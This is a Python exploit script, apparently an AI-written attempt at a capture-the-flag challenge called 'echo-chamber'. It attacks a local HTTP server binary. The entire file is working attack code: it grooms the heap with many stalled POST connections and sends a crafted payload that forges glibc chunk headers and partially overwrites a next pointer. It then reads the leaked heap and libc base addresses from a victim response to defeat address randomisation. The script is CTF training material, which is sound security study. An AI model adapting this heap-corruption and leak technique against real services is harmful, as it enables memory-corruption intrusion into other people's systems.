#!/usr/bin/env python3
from __future__ import annotations

import argparse
import importlib.util
import os
import re
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p7 = load("p7", ROOT / "solve" / "attempt-gpt-07" / "partial_next_byte_dual_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

HOST = b"Host: x\r\n"
SRC_MARK = b"H7SRC23!"
HOST_FIRST_VICTIM_LEN = 0x1E0
HOST_FIRST_VICTIM_PRIME = 0x1D0
HOST_LAST_VICTIM_LEN = 0x1C0
HOST_LAST_VICTIM_PRIME = 0x1B0
SOURCE_TO_VICTIM = 0x70
P_TO_FAKE_CHUNK = 0x190
P_TO_FAKE_USER = P_TO_FAKE_CHUNK + 0x10
FAKE_SIZE = 0x40
FAKE_NEXT_OFF = P_TO_FAKE_CHUNK + FAKE_SIZE
FAKE_NEXTNEXT_OFF = FAKE_NEXT_OFF + 0x40
HOST_FIRST_BODY_NEXT_OFF = 0x1E0
HOST_FIRST_B_CHUNK = HOST_FIRST_BODY_NEXT_OFF + 0x20 + 0x40
HOST_FIRST_TARGET_NEXT = HOST_FIRST_B_CHUNK + 0x10
HOST_FIRST_HEAP_FD_OFF = 0x2A10
HOST_LAST_BODY_NEXT_OFF = 0x1C0
HOST_LAST_B_CHUNK = HOST_LAST_BODY_NEXT_OFF + 0x40
HOST_LAST_HOST_CHUNK = HOST_LAST_BODY_NEXT_OFF + 0x80
HOST_LAST_TARGET_NEXT = HOST_LAST_HOST_CHUNK + 0x10
HOST_LAST_HEAP_FD_OFF = 0x2A10
TARGET_LOW_BYTE = 0x70
UNSORTED_HEAD_OFF = p7.UNSORTED_HEAD_OFF
DEFAULT_GUARDS = 40


def p64(x: int) -> bytes:
    return struct.pack("<Q", x & ((1 << 64) - 1))


def u64(buf: bytes) -> int:
    if len(buf) != 8:
        raise ValueError("need 8 bytes")
    return struct.unpack("<Q", buf)[0]


def read_mem(pid: int, addr: int, n: int) -> bytes:
    fd = os.open(f"/proc/{pid}/mem", os.O_RDONLY)
    try:
        return os.pread(fd, n, addr)
    finally:
        os.close(fd)


def reqline(method: bytes, path: bytes) -> bytes:
    return method + b" " + path + b" HTTP/1.1\r\n"


def add_host(order: str, first: bytes, rest: bytes, body: bytes = b"") -> bytes:
    if order == "first":
        return first + HOST + rest + b"\r\n" + body
    if order == "last":
        return first + rest + HOST + b"\r\n" + body
    raise ValueError(order)


def victim_len(order: str) -> int:
    return HOST_LAST_VICTIM_LEN if order == "last" else HOST_FIRST_VICTIM_LEN


def victim_prime(order: str) -> int:
    return HOST_LAST_VICTIM_PRIME if order == "last" else HOST_FIRST_VICTIM_PRIME


def body_next_off(order: str) -> int:
    return HOST_LAST_BODY_NEXT_OFF if order == "last" else HOST_FIRST_BODY_NEXT_OFF


def connect() -> socket.socket:
    s = socket.create_connection(("127.0.0.1", p7.PORT), timeout=5)
    s.settimeout(5)
    return s


def recv_until(sock: socket.socket, marker: bytes, limit: int = 0x20000) -> bytes:
    out = bytearray()
    while marker not in out and len(out) < limit:
        c = sock.recv(4096)
        if not c:
            break
        out += c
    return bytes(out)


def recv_response(sock: socket.socket, timeout: float = 3.0) -> bytes:
    out = bytearray()
    end = time.time() + timeout
    sock.settimeout(0.15)
    while time.time() < end:
        try:
            c = sock.recv(8192)
        except socket.timeout:
            continue
        except OSError:
            break
        if not c:
            break
        out += c
        if b"\r\n\r\n" in out:
            head, body = bytes(out).split(b"\r\n\r\n", 1)
            m = re.search(br"Content-Length: (\d+)", head)
            if m and len(body) >= int(m.group(1)):
                break
    return bytes(out)


def prewarm(order: str) -> None:
    socks: list[socket.socket] = []
    try:
        for i in range(p7.PRESPAWN_WORKERS):
            s = connect()
            req = add_host(
                order,
                reqline(b"GET", f"/warm{i:02d}".encode()),
                f"Connection: keep-alive\r\nX: Y{i}\r\n".encode(),
            )
            s.sendall(req)
            r = recv_until(s, b"Try Harder.\n")
            if b"Try Harder.\n" not in r:
                raise RuntimeError(f"warm {i} failed: {r[:80]!r}")
            socks.append(s)
        for s in socks:
            s.close()
        time.sleep(0.25)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


def blocked_post(order: str, path: str, length: int, initial: bytes = b"") -> socket.socket:
    s = connect()
    req = add_host(
        order,
        reqline(b"POST", path.encode()),
        f"Content-Length: {length}\r\n".encode(),
        initial,
    )
    s.sendall(req)
    return s


def two_header_trigger(order: str) -> socket.socket:
    s = connect()
    first = reqline(b"GET", b"/h7trigger")
    if order == "first":
        req = first + HOST + b"A: AAAAMARK111XXXXXXXXXXX\r\nB: BBBBMARK222YYYYYYYYYYY\r\n"
    elif order == "last":
        req = first + b"A: AAAAMARK111XXXXXXXXXXX\r\nB: BBBBMARK222YYYYYYYYYYY\r\n" + HOST
    else:
        raise ValueError(order)
    s.sendall(req)
    return s


def build_payload(order: str) -> bytes:
    if order == "first":
        body_next = body_next_off(order)
        target_next = HOST_FIRST_TARGET_NEXT
        # victim request: Host chunk, then Content-Length chunk, then body
        victim_headers = (
            (0x10, 0x21, 0x20),  # Host
            (0x30, 0x31, 0x40),  # Content-Length, list head
        )
        stop_next_at = 0x40
        trigger_chunks = (
            (body_next, 0x21),                  # Host, skipped
            (body_next + 0x20, 0x41),           # A, skipped
            (HOST_FIRST_B_CHUNK, 0x41),         # B, freed first
        )
    elif order == "last":
        body_next = body_next_off(order)
        target_next = HOST_LAST_TARGET_NEXT
        # victim request: Content-Length chunk, then Host chunk, then body
        victim_headers = (
            (0x10, 0x31, 0x20),  # Content-Length
            (0x40, 0x21, 0x50),  # Host, list head
        )
        stop_next_at = 0x50
        trigger_chunks = (
            (body_next, 0x41),                  # A, skipped
            (HOST_LAST_B_CHUNK, 0x41),          # B, skipped
            (HOST_LAST_HOST_CHUNK, 0x21),       # Host, freed first
        )
    else:
        raise ValueError(order)

    span_len = SOURCE_TO_VICTIM + target_next + 1
    buf = bytearray(b"C" * span_len)

    for off, size, _user in victim_headers:
        buf[off:off + 8] = p64(0)
        buf[off + 8:off + 16] = p64(size)
    buf[stop_next_at:stop_next_at + 8] = p64(0)

    body_hdr = SOURCE_TO_VICTIM - 0x10
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(body_next_off(order) + 0x11)

    P = SOURCE_TO_VICTIM
    fake = P + P_TO_FAKE_CHUNK
    fake_user = P + P_TO_FAKE_USER
    buf[fake:fake + 8] = p64(0)
    buf[fake + 8:fake + 16] = p64(FAKE_SIZE | 1)
    buf[fake_user:fake_user + 8] = p64(0)
    buf[fake_user + 8:fake_user + 16] = p64(0)

    nxt = P + FAKE_NEXT_OFF
    buf[nxt:nxt + 8] = p64(FAKE_SIZE)
    buf[nxt + 8:nxt + 16] = p64(0x41)
    nextnext = P + FAKE_NEXTNEXT_OFF
    if nextnext + 0x10 <= len(buf):
        buf[nextnext + 8:nextnext + 16] = p64(0x1)

    for off, size in trigger_chunks:
        a = P + off
        if a + 0x10 <= len(buf):
            buf[a:a + 8] = p64(0)
            buf[a + 8:a + 16] = p64(size)

    buf[P + target_next] = TARGET_LOW_BYTE
    return bytes(buf)


def inspect_layout(proc_pid: int, order: str) -> None:
    maps = p5.parse_maps(proc_pid)
    chal_base = p5.base_for(maps, "/chal")
    frames = p5.readn_frames(proc_pid, chal_base)
    srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF]
    victims = [f for f in frames if int(f["length"]) == victim_len(order)]
    trig_hits = p5.find_bytes(proc_pid, b"BBBBMARK222")
    source = int(srcs[0]["data"])
    victim = int(victims[0]["data"])
    same = []
    for h in trig_hits:
        mp = p5.mapping_for(maps, h)
        if mp and mp.contains(source):
            same.append(h)
    print(f"layout order={order} S={source:#x} P={victim:#x} P-S={victim-source:#x}")
    for h in same:
        # marker starts two bytes into B's value; value starts at chunk+0x20+2
        chunk = h - 0x22
        q = read_mem(proc_pid, chunk, 0x80)
        nxt = u64(q[0x10:0x18])
        prev = u64(q[0x00:0x08])
        size = u64(q[0x08:0x10])
        print(
            f"  B_chunk={chunk:#x} B-P={chunk-victim:#x} prev={prev:#x} size={size:#x} "
            f"B_next={nxt:#x} B_next-P={nxt-victim:#x}"
        )
        for off in (-0x40, 0, 0x40):
            hdr = chunk + off
            qq = read_mem(proc_pid, hdr, 0x20)
            print(
                f"    hdr{off:+#x}={hdr:#x} relP={hdr-victim:#x} "
                f"prev={u64(qq[0:8]):#x} size={u64(qq[8:16]):#x} "
                f"next={u64(qq[16:24]):#x}"
            )


def leak_once(order: str, layout: bool = False, verbose: bool = False, guards: int = DEFAULT_GUARDS) -> tuple[int, int]:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    with tempfile.TemporaryDirectory(prefix=f"echo-h7-{order}-") as td:
        rd = Path(td)
        p7.copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p7.TUNABLES
        proc = subprocess.Popen(
            ["./chal"],
            cwd=rd,
            env=env,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
            start_new_session=True,
        )
        socks: list[socket.socket] = []
        try:
            p7.wait_for_server(proc)
            prewarm(order)
            source = blocked_post(order, "/H7SRC23", -1, SRC_MARK)
            socks.append(source)
            time.sleep(0.03)
            for i in range(7):
                socks.append(blocked_post(order, f"/H7FA{i}", 0x400, b"A"))
                time.sleep(0.005)
            victim = blocked_post(order, "/H7VICTIM15", victim_len(order), b"V" * victim_prime(order))
            socks.append(victim)
            time.sleep(0.03)
            for i in range(7):
                socks.append(blocked_post(order, f"/H7FB{i}", 0x400, b"B"))
                time.sleep(0.005)
            trigger = two_header_trigger(order)
            socks.append(trigger)
            time.sleep(0.05)
            for i in range(guards):
                socks.append(blocked_post(order, f"/H7GUARD{i}", 0x400, b"G"))
                time.sleep(0.005)
            time.sleep(0.8)
            if layout:
                inspect_layout(proc.pid, order)

            payload = build_payload(order)
            if verbose:
                print(f"payload_len={len(payload):#x} target_low={TARGET_LOW_BYTE:#x}")
            source.sendall(payload[len(SRC_MARK):])
            time.sleep(0.05)
            trigger.sendall(b"\r\n")
            tr = recv_until(trigger, b"Try Harder.\n", limit=0x1000)
            if b"Try Harder.\n" not in tr:
                raise RuntimeError(f"trigger bad: {tr[:80]!r}")
            time.sleep(0.1)
            if proc.poll() is not None:
                err = proc.stderr.read().decode(errors="replace") if proc.stderr else ""
                raise RuntimeError(f"server died after trigger: {err!r}")
            if layout:
                maps = p5.parse_maps(proc.pid)
                chal_base = p5.base_for(maps, "/chal")
                frames = p5.readn_frames(proc.pid, chal_base)
                victims = [f for f in frames if int(f["length"]) == victim_len(order)]
                if victims:
                    paddr = int(victims[0]["data"])
                    fake_user_abs = paddr + P_TO_FAKE_USER
                    b_rel = HOST_FIRST_B_CHUNK if order == "first" else HOST_LAST_HOST_CHUNK
                    b_abs = paddr + b_rel
                    fq = read_mem(proc.pid, fake_user_abs, 0x20)
                    bq = read_mem(proc.pid, b_abs, 0x30)
                    print(
                        f"  after-trigger fake_user={fake_user_abs:#x} "
                        f"q0={u64(fq[0:8]):#x} q1={u64(fq[8:16]):#x}"
                    )
                    print(
                        f"  after-trigger fd_chunk={b_abs:#x} "
                        f"prev={u64(bq[0:8]):#x} size={u64(bq[8:16]):#x} "
                        f"fd={u64(bq[16:24]):#x} bk={u64(bq[24:32]):#x}"
                    )

            victim.sendall(b"D" * (victim_len(order) - victim_prime(order)))
            resp = recv_response(victim, timeout=3.0)
            if b"\r\n\r\n" not in resp:
                raise RuntimeError(f"no victim response: {resp[:80]!r}")
            body = resp.split(b"\r\n\r\n", 1)[1]
            if len(body) < victim_len(order):
                raise RuntimeError(f"short victim body: {len(body):#x}")
            heap_fd = u64(body[P_TO_FAKE_USER:P_TO_FAKE_USER + 8])
            libc_bk = u64(body[P_TO_FAKE_USER + 8:P_TO_FAKE_USER + 16])
            return heap_fd, libc_bk
        finally:
            for s in socks:
                try:
                    s.close()
                except OSError:
                    pass
            if proc.poll() is None:
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                try:
                    proc.wait(timeout=1)
                except subprocess.TimeoutExpired:
                    pass


def heap_fd_offset(order: str) -> int:
    if order == "first":
        return HOST_FIRST_HEAP_FD_OFF
    if order == "last":
        return HOST_LAST_HEAP_FD_OFF
    raise ValueError(order)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--order", choices=("first", "last", "both"), default="both")
    ap.add_argument("--tries", type=int, default=3)
    ap.add_argument("--layout", action="store_true")
    ap.add_argument("--guards", type=int, default=DEFAULT_GUARDS)
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()
    orders = ("first", "last") if args.order == "both" else (args.order,)
    ok_all = True
    for order in orders:
        ok = False
        for i in range(args.tries):
            try:
                heap_fd, libc_bk = leak_once(order, layout=args.layout and i == 0, verbose=args.verbose, guards=args.guards)
                heap_base = heap_fd - heap_fd_offset(order)
                libc_base = libc_bk - UNSORTED_HEAD_OFF
                sane = (
                    heap_fd & 0xF == 0
                    and heap_base & 0xFFF == 0
                    and libc_bk >> 40
                    and libc_base & 0xFFF == 0
                )
                print(
                    f"{order} attempt {i + 1}: "
                    f"heap_fd={heap_fd:#x} heap_base={heap_base:#x} "
                    f"libc_bk={libc_bk:#x} libc_base={libc_base:#x} ok={bool(sane)}"
                )
                if sane:
                    ok = True
                    break
            except Exception as e:
                print(f"{order} attempt {i + 1} failed: {e}", file=sys.stderr)
                time.sleep(0.2)
        ok_all = ok_all and ok
    return 0 if ok_all else 1


if __name__ == "__main__":
    raise SystemExit(main())
